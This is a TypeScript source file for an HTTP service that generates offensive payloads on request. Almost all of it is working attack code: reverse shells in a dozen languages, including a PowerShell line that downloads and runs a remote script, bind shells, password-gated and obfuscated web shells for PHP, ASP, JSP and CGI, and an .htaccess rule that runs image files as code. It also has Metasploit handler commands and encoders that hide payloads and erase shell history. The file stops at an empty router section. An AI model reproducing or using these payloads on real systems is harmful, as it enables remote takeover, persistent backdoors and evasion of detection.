/**
 * Payload Generator Service
 * Comprehensive Reverse Shell & Payload Generator
 * Port: 3064
 */

import { serve } from "bun";

// ============================================================================
// Types & Interfaces
// ============================================================================

interface PayloadRequest {
  type: string;
  ip?: string;
  port?: number | string;
  encode?: string;
  xorKey?: string;
  shell?: string;
  listenerIp?: string;
  listenerPort?: number | string;
  payload?: string;
  encoding?: string;
  os?: string;
  method?: string;
  filename?: string;
  password?: string;
}

interface WebShellRequest {
  language: string;
  password?: string;
  obfuscate?: boolean;
  method?: string;
  filename?: string;
}

interface BindShellRequest {
  type: string;
  port: number | string;
  encode?: string;
  shell?: string;
}

interface ListenerRequest {
  type: string;
  ip?: string;
  port: number | string;
  ssl?: boolean;
  key?: string;
}

// ============================================================================
// Reverse Shell Payloads Database
// ============================================================================

const reverseShellPayloads: Record<string, (ip: string, port: string | number, shell?: string) => string[]> = {
  // Bash
  bash: (ip, port) => [
    `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
    `bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'`,
    `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
    `/bin/bash -i > /dev/tcp/${ip}/${port} 0<&1 2>&1`,
    `exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do $line 2>&5 >&5; done`,
    `bash -i 5<> /dev/tcp/${ip}/${port} 0<&5 1>&5 2>&5`,
  ],

  // Python
  python: (ip, port) => [
    `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    `python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"]);s.close()'`,
    `python3 -c 'import socket,pty,os;s=socket.socket();s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`,
    `export RHOST="${ip}";export RPORT=${port};python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.environ["RHOST"],int(os.environ["RPORT"])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'`,
    `python3 -c "exec(\\"import socket, subprocess, os; s = socket.socket(); s.connect(('${ip}', ${port})); [os.dup2(s.fileno(), x) for x in range(3)]; subprocess.call(['/bin/sh', '-i'])\\")"`,
  ],

  // Perl
  perl: (ip, port) => [
    `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    `perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,
    `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,2,1,6);connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/*") or die;"cannot exec: $!"'`,
    `perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,
  ],

  // PHP
  php: (ip, port) => [
    `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    `php -r '$s=fsockopen("${ip}",${port});shell_exec("/bin/sh -i <&3 >&3 2>&3");'`,
    `php -r '$s=fsockopen("${ip}",${port});system("/bin/sh -i <&3 >&3 2>&3");'`,
    `php -r '$s=fsockopen("${ip}",${port});passthru("/bin/sh -i <&3 >&3 2>&3");'`,
    `php -r '$s=fsockopen("${ip}",${port});popen("/bin/sh -i <&3 >&3 2>&3", "r");'`,
    `php -r '$proc=proc_open("/bin/sh",array(0=>array("pipe","r"),1=>array("pipe","w"),2=>array("pipe","w")),$pipes);stream_socket_client("tcp://${ip}:${port}");foreach($pipes as $pipe){$proc&&fclose($pipe);}'`,
  ],

  // Ruby
  ruby: (ip, port) => [
    `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
    `ruby -rsocket -e'exit if fork;c=TCPSocket.new("${ip}",${port});while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
    `ruby -rsocket -e's=TCPSocket.new("${ip}",${port});exec "/bin/sh -i"<s>s 2>s'`,
    `ruby -rsocket-e 'c=TCPSocket.new("${ip}","${port}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
  ],

  // Netcat
  netcat: (ip, port) => [
    `nc -e /bin/sh ${ip} ${port}`,
    `nc -e /bin/bash ${ip} ${port}`,
    `nc -c ${ip} ${port}`,
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
    `rm f;mkfifo f;cat f|/bin/sh -i 2>&1|nc ${ip} ${port} > f`,
    `rm -f x;mknod x p && nc ${ip} ${port} 0<x | /bin/sh 1>x`,
    `nc ${ip} ${port} -e /bin/sh`,
    `/bin/busybox nc ${ip} ${port} -e /bin/sh`,
    `ncat ${ip} ${port} -e /bin/bash`,
    `ncat --ssl ${ip} ${port} -e /bin/bash`,
  ],

  // PowerShell
  powershell: (ip, port) => {
    const basePayload = `$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
    return [
      `powershell -nop -c "${basePayload}"`,
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "${basePayload}"`,
      `powershell -windowstyle hidden -e ${Buffer.from(basePayload).toString('base64')}`,
      `echo ${Buffer.from(basePayload).toString('base64')} | powershell -NoP -NonI -EncodedCommand`,
      `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://${ip}/shell.ps1')"`,
    ];
  },

  // Java
  java: (ip, port) => [
    `java -c 'Runtime r = Runtime.getRuntime();Process p = r.exec(new String[]{"/bin/sh","-i","-c","exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do \\$line 2>&5 >&5; done"});p.waitFor();'`,
    `r = Runtime.getRuntime(); p = new String[]{"/bin/bash","-c","exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do \$line 2>&5 >&5; done"}; r.exec(p);`,
    `public class Rev { public static void main(String[] args) throws Exception { Process p=new ProcessBuilder("/bin/bash").redirectErrorStream(true).start();Socket s=new Socket("${ip}",${port});InputStream pi=p.getInputStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);}p.destroy();}}`,
  ],

  // Telnet
  telnet: (ip, port) => [
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet ${ip} ${port} > /tmp/f`,
    `telnet ${ip} ${port} | /bin/bash | telnet ${ip} $((${port}+1))`,
    `TF=$(mktemp);tail -f $TF | /bin/sh -i 2>&1 | telnet ${ip} ${port} > $TF`,
    `rm f;mkfifo f;sh -i <f 2>&1 | telnet ${ip} ${port} > f`,
    `telnet ${ip} ${port} | /bin/sh | telnet ${ip} 4445`,
  ],

  // Socat
  socat: (ip, port) => [
    `socat TCP:${ip}:${port} EXEC:"bash -li",pty,stderr,setsid,sigint,sane`,
    `socat TCP:${ip}:${port} EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
    `socat tcp-connect:${ip}:${port} exec:/bin/sh,pty,stderr,setsid,sigint,sane`,
    `socat OPEN:/dev/tty,raw,echo=0 TCP:${ip}:${port}`,
    'socat FILE:`tty`,raw,echo=0 TCP:' + ip + ':' + port.toString(),
    `socat -d -d TCP:${ip}:${port} EXEC:sh,pty,stderr,setsid,sigint,sane`,
  ],

  // Awk/Gawk
  awk: (ip, port) => [
    `awk 'BEGIN{s="/inet/tcp/0/'${ip}'/'${port}'";do{printf "shell> "|& s;s|& getline c;if(c){while((c |& getline)>0)print $0 |& c;close(c)}}while(c!="exit")}' /dev/null`,
    `gawk 'BEGIN {Port = ${port}; IP = "${ip}"; s = "/inet/tcp/0/" IP "/" Port; while (1) { do { printf "> " |& s; s |& getline cmd; if (cmd) { while ((cmd |& getline line) > 0) print line |& s; close(cmd); } } while (cmd != "exit"); close(s); }}'`,
    `awk 'BEGIN{s="/inet/tcp/0/'${ip}'/'${port}'";for(;;){s|&getline c;if(c){while((c|&getline)>0)print|&c;close(c)}}}'`,
  ],

  // Zsh
  zsh: (ip, port) => [
    `zsh -i >& /dev/tcp/${ip}/${port} 0>&1`,
    `zmodload zsh/net/tcp && ztcp ${ip} ${port} && zsh >& $REPLY 2>&1 & REPLY=$?`,
    `zsh -c 'zmodload zsh/net/tcp && xztcp ${ip} ${port} && zsh >& $REPLY 2>&1 0>&1'`,
    `zsh -c 'exec 3<>/dev/tcp/${ip}/${port};zsh <&3 >&3 2>&3'`,
  ],

  // Node.js
  nodejs: (ip, port) => [
    `node -e 'const net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh");const client=new net.Socket();client.connect(${port},"${ip}",()=>{client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client)});'`,
    `node -e '(function(){var require global.require||global.process.mainModule.constructor._load;var net=require("net"),spawn=require("child_process").spawn;var c=net.createConnection(${port},"${ip}",function(){var sh=spawn("/bin/sh",[]);c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c)})})()'`,
    `node -e 'var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []); var s = new net.Socket(); s.connect(${port}, "${ip}", function () { s.pipe(sh.stdin); sh.stdout.pipe(s); sh.stderr.pipe(s); });'`,
    `require("child_process").exec("bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'")`,
  ],

  // Lua
  lua: (ip, port) => [
    `lua -e 'local s=require("socket");local t=s.tcp();t:connect("${ip}",${port});while true do local r=t:receive();local f=io.popen(r,"r");local o=f:read("*a");f:close();t:send(o);end'`,
    `lua -e 'local socket=require("socket");local server=socket.tcp();server:connect("${ip}",${port});while true do local line=server:receive();local handle=io.popen(line,"r");local output=handle:read("*a");handle:close();server:send(output);end'`,
    `lua5.1 -e 'local s=socket.tcp() s:connect("${ip}",${port}) while true do local r,l=s:receive() if r==nil then break end local f=io.popen(l,"r") local o=f:read("*a") f:close() s:send(o) end'`,
  ],

  // C Source Code
  c: (ip, port) => [
    `#include <stdio.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main(int argc, char *argv[]) {
    struct sockaddr_in sa;
    int s;

    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = inet_addr("${ip}");
    sa.sin_port = htons(${port});

    s = socket(AF_INET, SOCK_STREAM, 0);
    connect(s, (struct sockaddr *)&sa, sizeof(sa));
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);

    execve("/bin/sh", 0, 0);
    return 0;
}`,
    `#include <stdio.h>
#include <sys/socket.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main(void) {
    int sockfd;
    struct sockaddr_in srv_addr;
    
    sockfd = socket(AF_INET, SOCK_STREAM, 0);
    srv_addr.sin_family = AF_INET;
    srv_addr.sin_port = htons(${port});
    srv_addr.sin_addr.s_addr = inet_addr("${ip}");
    
    connect(sockfd, (struct sockaddr *)&srv_addr, sizeof(srv_addr));
    dup2(sockfd, 0);
    dup2(sockfd, 1);
    dup2(sockfd, 2);
    
    char *argv[] = {"/bin/sh", NULL};
    execve("/bin/sh", argv, NULL);
    return 0;
}`,
  ],
};

// ============================================================================
// Bind Shell Payloads
// ============================================================================

const bindShellPayloads: Record<string, (port: string | number, shell?: string) => string[]> = {
  bash: (port) => [
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -lvp ${port} >/tmp/f`,
    `while true; do nc -lvp ${port} -e /bin/sh; done`,
    `bash -c 'bash -i >& /dev/tcp/0.0.0.0/${port} 0>&1'`,
  ],
  
  python: (port) => [
    `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",${port}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    `python -c 'import socket,subprocess;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",${port}));s.listen(1);c,_=s.accept();[os.dup2(c.fileno(),x) for x in (0,1,2)];subprocess.call(["/bin/sh","-i"])'`,
  ],
  
  perl: (port) => [
    `perl -e 'use Socket;$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,1);accept(C,S);open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");'`,
  ],
  
  php: (port) => [
    `php -r '$s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_bind($s,"0.0.0.0",${port});socket_listen($s,1);$c=socket_accept($s);for($i=0;$i<=2;$i++)dup2($c,$i);exec("/bin/sh -i");'`,
  ],
  
  ruby: (port) => [
    `ruby -rsocket -e 's=TCPServer.new("0.0.0.0",${port});c=s.accept;IO.popen("/bin/sh","r+"){|io|c.print(io.read)while !c.eof?}'`,
    `ruby -rsocket -e 'f=TCPServer.new("0.0.0.0",${port}).accept;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
  ],
  
  netcat: (port) => [
    `nc -lvp ${port} -e /bin/sh`,
    `nc -lnvp ${port} -e /bin/bash`,
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -lvnp ${port} >/tmp/f`,
    `ncat -lvp ${port} -e /bin/sh`,
  ],
  
  socat: (port) => [
    `socat TCP-LISTEN:${port},reuseaddr EXEC:"bash -li",pty,stderr,setsid,sigint,sane`,
    `socat TCP-LISTEN:${port},fork EXEC:/bin/sh`,
  ],
  
  nodejs: (port) => [
    `node -e 'const net=require("net"),cp=require("child_process");net.createServer(s=>{const sh=cp.spawn("/bin/sh");s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s)}).listen(${port},"0.0.0.0")'`,
  ],
};

// ============================================================================
// Web Shell Payloads
// ============================================================================

const webShellPayloads: Record<string, (password?: string) => string[]> = {
  php_simple: (password = "cmd") => [`<?php if(isset($_POST['${password}'])){echo '<pre>';system($_POST['${password}']);echo '</pre>';}?>`],
  
  php_obfuscated: (password = "cmd") => [
    `<?php @eval($_POST['${password}']);?>`,
    `<?php $_='${password}';@$$_($_REQUEST[$_]);?>`,
    `<?php $a='sys'.'tem';@$_POST['${password}']?$a($_POST['${password}']):'';?>`,
    `<?php function a($b){return $b;}a($_POST['${password}'])&&system($_POST['${password}']);?>`,
    `<?php @$_++;$__=("_"^"?").("%"^"@").("!"^"{").("~"^"]");$___=("$__");@$___($_POST['${password}']);?>`,
  ],
  
  php_image: (password = "cmd") => [
    `\xff\xd8\xff\xe0<?php if(isset($_POST['${password}'])){system($_POST['${password}']);}?>\xff\xd9`,
    `GIF89a<?php if(isset($_POST['${password}'])){system($_POST['${password}']);}?>`,
    `<html><body><?php if(isset($_POST['${password}'])){system($_POST['${password}']);}?></body></html>`,
  ],
  
  asp: (password = "cmd") => [
    `<%@ Language=VBScript %><%If Request("${password}")<>"" Then ExecuteGlobal Request("${password}")%>`,
    `<%eval request("${password}")%>`,
    `<%execute request("${password}")%>`,
    `<%Set o = Server.CreateObject("wscript.shell"):o.run cmd.exe /c "&request("${password}")&"", 0 %>`
  ],
  
  aspx: (password = "cmd") => [
    `<%@ Page Language="Jscript"%><%eval(Request.Item["${password}"],"unsafe");%>`,
    `<%@ Import Namespace="System.Reflection" %><%@ Import Namespace="System.Runtime.CompilerServices" %><%@ Page Language="C#" %><%Response.Write(new AssemblyLoad().GetType("System.Diagnostics.Process").GetMethods()[91].Invoke(null,new object[]{"cmd.exe /c "+Request["${password}"]}));%>`,
  ],
  
  jsp: (password = "cmd") => [
    `<%Runtime.getRuntime().exec(request.getParameter("${password}"));%>`,
    `<%@ page import="java.util.*,java.io.*"%><HTML><BODY><FORM METHOD="GET" NAME="myform" ACTION=""><INPUT TYPE="text" NAME="cmd"><INPUT TYPE="submit" VALUE="Send"></FORM><pre><%if(request.getParameter("cmd")!=null){out.println("Command: " + request.getParameter("cmd") + "<BR>");Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));OutputStream os = p.getInputStream();InputStream in = p.getInputStream();DataInputStream dis = new DataInputStream(in);String disr = dis.readLine();while(disr!=null){out.println(disr);disr = dis.readLine();}}%></pre></BODY></HTML>`,
  ],
  
  cgi: (password = "cmd") => [
    `#!/bin/bash\necho Content-type: text/html\necho ""\neval \$(echo \${QUERY_STRING}|tr '&' ';')\nif [ "\$${password}" ]; then echo "<pre>";\$${password}; echo "</pre>"; fi`,
  ],
  
  htaccess: () => [
    `AddType application/x-httpd-php .jpg\nAddHandler application/x-httpd-php .jpg\nOptions +FollowSymLinks +MultiViews\nDirectoryIndex index.jpg`,
    `Options +ExecCGI\nAddHandler cgi-script .gif\nRewriteEngine on\nRewriteRule ^.*\\.gif\$ /backdoor.gif [NC,L]`,
  ],
};

// ============================================================================
// Listener Commands
// ============================================================================

const listenerCommands: Record<string, (ip: string, port: string | number, options?: Partial<ListenerRequest>) => string[]> = {
  netcat: (ip, port) => [
    `nc -lvnp ${port}`,
    `nc -vlp ${port}`,
    `nc -lk ${port}`,
  ],
  
  ncat: (ip, port, options) => {
    const cmds = [`ncat -lvnp ${port}`];
    if (options?.ssl) {
      cmds.push(`ncat --ssl -lvnp ${port}`);
      cmds.push(`ncat --ssl --ssl-cert cert.pem --ssl-key key.pem -lvnp ${port}`);
    }
    return cmds;
  },
  
  rlwrap: (ip, port) => [
    `rlwrap nc -lvnp ${port}`,
    `rlwrap -a nc -lvnp ${port}`,
  ],
  
  socat: (ip, port, options) => {
    const cmds = [
      `socat FILE:\`tty\`,raw,echo=0 TCP-LISTEN:${port}`,
      `socat TCP-LISTEN:${port},reuseaddr STDOUT`
    ];
    if (options?.ssl) {
      cmds.push(`socat OPENSSL-LISTEN:${port},cert=cert.pem,key=key.pem,verify=0,fork STDOUT`);
    }
    return cmds;
  },
  
  python: (ip, port) => [
    `python3 -c 'import socket,os;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",${port}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);import pty;pty.spawn("/bin/bash")'`,
    `python -m http.server ${port}`,
  ],
  
  pwncat: (ip, port) => [
    `pwncat -lp ${port}`,
    `pwncat -lp ${port} --method python`,
  ],
  
  msfvenom: (ip, port) => [
    `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD generic/shell_reverse_tcp; set LHOST ${ip}; set LPORT ${port}; run"`,
    `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x86/meterpreter/reverse_tcp; set LHOST ${ip}; set LPORT ${port}; run"`,
    `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST ${ip}; set LPORT ${port}; run"`,
    `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD cmd/unix/reverse_bash; set LHOST ${ip}; set LPORT ${port}; run"`,
  ],
  
  powercat: (ip, port) => [
    `powercat -l -p ${port}`,
    `powercat -l -p ${port} -e cmd.exe`,
    `powercat -l -p ${port} -k -v`,
  ],
};

// ============================================================================
// Obfuscation Functions
// ============================================================================

function toBase64(input: string): string {
  return Buffer.from(input).toString('base64');
}

function fromBase64(input: string): string {
  try {
    return Buffer.from(input, 'base64').toString('utf-8');
  } catch {
    return input;
  }
}

function xorEncrypt(input: string, key: string = "KEY"): string {
  let result = '';
  for (let i = 0; i < input.length; i++) {
    result += String.fromCharCode(
      input.charCodeAt(i) ^ key.charCodeAt(i % key.length)
    );
  }
  return result;
}

function toHex(input: string): string {
  let hex = '';
  for (let i = 0; i < input.length; i++) {
    const h = input.charCodeAt(i).toString(16);
    hex += '\\x' + (h.length === 2 ? h : '0' + h);
  }
  return hex;
}

function urlEncode(input: string): string {
  return encodeURIComponent(input);
}

function generateRandomVarName(length: number = 8): string {
  const chars = 'abcdefghijklmnopqrstuvwxyz';
  let name = chars[Math.floor(Math.random() * chars.length)];
  for (let i = 1; i < length; i++) {
    name += chars[Math.floor(Math.random() * chars.length)] + Math.floor(Math.random() * 10);
  }
  return name;
}

function randomizeVariables(payload: string): string {
  const varPattern = /\$([a-zA-Z_][a-zA-Z0-9_]*)/g;
  const replacements = new Map<string, string>();
  
  return payload.replace(varPattern, (match, varName) => {
    if (!replacements.has(varName)) {
      replacements.set(varName, generateRandomVarName());
    }
    return '$' + replacements.get(varName)!;
  });
}

function insertDeadCode(payload: string): string {
  const deadCodeSnippets = [
    '_=$((RANDOM))',
    'unset HISTFILE',
    'export PATH=/usr/bin:$PATH',
    'true',
    ':',
    '[ ]',
    '((1))',
  ];
  
  const lines = payload.split(';');
  const result: string[] = [];
  
  for (const line of lines) {
    result.push(line);
    if (Math.random() > 0.6) {
      result.push(deadCodeSnippets[Math.floor(Math.random() * deadCodeSnippets.length)]);
    }
  }
  
  return result.join(';');
}

function splitString(payload: string): string {
  // Split into chunks and concatenate
  const chunkSize = Math.ceil(payload.length / 4);
  const chunks: string[] = [];
  
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(`"${payload.slice(i, i + chunkSize)}"`);
  }
  
  return chunks.join('.');
}

// ============================================================================
// Encoding/Obfuscation Application
// ============================================================================

function applyEncoding(payload: string, encoding: string, xorKey?: string): string {
  switch (encoding.toLowerCase()) {
    case 'base64':
      return toBase64(payload);
      
    case 'xor':
      if (!xorKey) xorKey = 'SECRET';
      const encrypted = xorEncrypt(payload, xorKey);
      return toHex(encrypted);
      
    case 'url':
      return urlEncode(payload);
      
    case 'hex':
      return toHex(payload);
      
    case 'randomize':
      return randomizeVariables(payload);
      
    case 'deadcode':
      return insertDeadCode(payload);
      
    case 'split':
      return splitString(payload);
      
    default:
      return payload;
  }
}

function getDecodedCommand(encodedPayload: string, encoding: string, xorKey?: string): string {
  switch (encoding.toLowerCase()) {
    case 'base64':
      return `echo '${encodedPayload}' | base64 -d | bash`;
      
    case 'xor': {
      if (!xorKey) xorKey = 'SECRET';
      return `# XOR decode with key '${xorKey}'\n# Use: python3 -c "import sys; print(''.join(chr(ord(c)^ord('${xorKey}'[i%len('${xorKey}')])) for i,c in enumerate(bytes.fromhex('${encodedPayload}'.replace('\\\\x','')))))" | bash`;
    }
      
    case 'url':
      return `echo '${encodedPayload}' | python3 -c "import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read()))" | bash`;
      
    case 'hex':
      return `echo -e '${encodedPayload}' | bash`;
      
    default:
      return encodedPayload;
  }
}

// ============================================================================
// API Handlers
// ============================================================================

async function handleGenerateReverseShell(req: Request): Promise<Response> {
  try {
    const body = await req.json() as PayloadRequest;
    const { type = 'bash', ip = '127.0.0.1', port = 4444, encode, xorKey, shell } = body;

    if (!ip || !port) {
      return jsonResponse({ error: 'IP and port are required' }, 400);
    }

    const generator = reverseShellPayloads[type.toLowerCase()];
    if (!generator) {
      return jsonResponse({ error: `Unknown reverse shell type: ${type}`, availableTypes: Object.keys(reverseShellPayloads) }, 400);
    }

    let payloads = generator(ip.toString(), port.toString(), shell);
    
    if (encode) {
      payloads = payloads.map(p => applyEncoding(p, encode, xorKey));
    }

    return jsonResponse({
      type,
      ip,
      port,
      encoding: encode || 'none',
      payloads,
      decodedCommand: encode ? getDecodedCommand(payloads[0], encode, xorKey) : undefined,
    });
  } catch (error) {
    return jsonResponse({ error: 'Invalid request body' }, 400);
  }
}

async function handleGenerateWebShell(req: Request): Promise<Response> {
  try {
    const body = await req.json() as WebShellRequest;
    const { language = 'php_simple', password = 'cmd', obfuscate = false } = body;

    const generator = webShellPayloads[language.toLowerCase()];
    if (!generator) {
      return jsonResponse({ error: `Unknown web shell language: ${language}`, availableTypes: Object.keys(webShellPayloads) }, 400);
    }

    let shells = generator(password);
    
    if (obfuscate && language.toLowerCase().includes('php')) {
      shells = shells.map(s => applyEncoding(s, 'base64'));
    }

    return jsonResponse({
      language,
      password,
      obfuscated: obfuscate,
      shells,
    });
  } catch (error) {
    return jsonResponse({ error: 'Invalid request body' }, 400);
  }
}

async function handleGenerateBindShell(req: Request): Promise<Response> {
  try {
    const body = await req.json() as BindShellRequest;
    const { type = 'netcat', port = 4444, encode, shell } = body;

    if (!port) {
      return jsonResponse({ error: 'Port is required' }, 400);
    }

    const generator = bindShellPayloads[type.toLowerCase()];
    if (!generator) {
      return jsonResponse({ error: `Unknown bind shell type: ${type}`, availableTypes: Object.keys(bindShellPayloads) }, 400);
    }

    let payloads = generator(port.toString(), shell);
    
    if (encode) {
      payloads = payloads.map(p => applyEncoding(p, encode));
    }

    return jsonResponse({
      type,
      port,
      encoding: encode || 'none',
      payloads,
    });
  } catch (error) {
    return jsonResponse({ error: 'Invalid request body' }, 400);
  }
}

async function handleGenerateListener(req: Request): Promise<Response> {
  try {
    const body = await req.json() as ListenerRequest;
    const { type = 'netcat', ip = '0.0.0.0', port = 4444, ssl = false, key } = body;

    if (!port) {
      return jsonResponse({ error: 'Port is required' }, 400);
    }

    const generator = listenerCommands[type.toLowerCase()];
    if (!generator) {
      return jsonResponse({ error: `Unknown listener type: ${type}`, availableTypes: Object.keys(listenerCommands) }, 400);
    }

    const commands = generator(ip.toString(), port.toString(), { ssl, key });

    return jsonResponse({
      type,
      ip,
      port,
      ssl,
      commands,
    });
  } catch (error) {
    return jsonResponse({ error: 'Invalid request body' }, 400);
  }
}

async function handleObfuscate(req: Request): Promise<Response> {
  try {
    const body = await req.json() as PayloadRequest;
    const { payload, encoding = 'base64', xorKey } = body;

    if (!payload) {
      return jsonResponse({ error: 'Payload is required' }, 400);
    }

    const encoded = applyEncoding(payload, encoding, xorKey);
    const decodeCommand = getDecodedCommand(encoded, encoding, xorKey);

    return jsonResponse({
      original: payload,
      encoding,
      encoded,
      decodeCommand,
    });
  } catch (error) {
    return jsonResponse({ error: 'Invalid request body' }, 400);
  }
}

function handleGetTypes(): Response {
  return jsonResponse({
    reverseShells: Object.keys(reverseShellPayloads),
    bindShells: Object.keys(bindShellPayloads),
    webShells: Object.keys(webShellPayloads),
    listeners: Object.keys(listenerCommands),
  });
}

function handleGetEncodings(): Response {
  return jsonResponse({
    encodings: [
      { id: 'base64', name: 'Base64 Encode', description: 'Standard Base64 encoding' },
      { id: 'xor', name: 'XOR Encryption', description: 'XOR with custom key, output as hex' },
      { id: 'url', name: 'URL Encoding', description: 'Percent URL encoding' },
      { id: 'hex', name: 'Hex Encoding', description: '\\x escaped hex format' },
      { id: 'randomize', name: 'Variable Randomization', description: 'Randomize variable names' },
      { id: 'deadcode', name: 'Dead Code Insertion', description: 'Insert harmless code between commands' },
      { id: 'split', name: 'String Splitting', description: 'Split and concatenate strings' },
    ],
  });
}

function handleRoot(): Response {
  return jsonResponse({
    service: 'Payload Generator',
    version: '1.0.0',
    description: 'Comprehensive Reverse Shell & Payload Generator Service',
    endpoints: {
      'GET /': 'Service information (this page)',
      'GET /types': 'List all available payload types',
      'GET /encodings': 'List available encodings/obfuscation methods',
      'POST /generate/reverse-shell': 'Generate reverse shell payload',
      'POST /generate/web-shell': 'Generate web shell payload',
      'POST /generate/bind-shell': 'Generate bind shell payload',
      'POST /generate/listener': 'Generate listener command',
      'POST /obfuscate': 'Obfuscate existing payload',
    },
    usage: {
      reverseShell: {
        method: 'POST',
        url: '/generate/reverse-shell',
        body: { type: 'string', ip: 'string', port: 'number', encode: 'optional string', xorKey: 'optional string' },
        example: { type: 'bash', ip: '10.10.14.5', port: 4444, encode: 'base64' },
      },
    },
  });
}

// ============================================================================
// Utility Functions
// ============================================================================

function jsonResponse(data: unknown, status: number = 200): Response {
  return new Response(JSON.stringify(data, null, 2), {
    status,
    headers: {
      'Content-Type': 'application/json',
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
    },
  });
}

// ============================================================================
// CORS Handler
// ============================================================================

function handleCors(req: Request): Response {
  return new Response(null, {
    status: 204,
    headers: {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
    },
  });
}

// ============================================================================
// Router
// ============================================================================

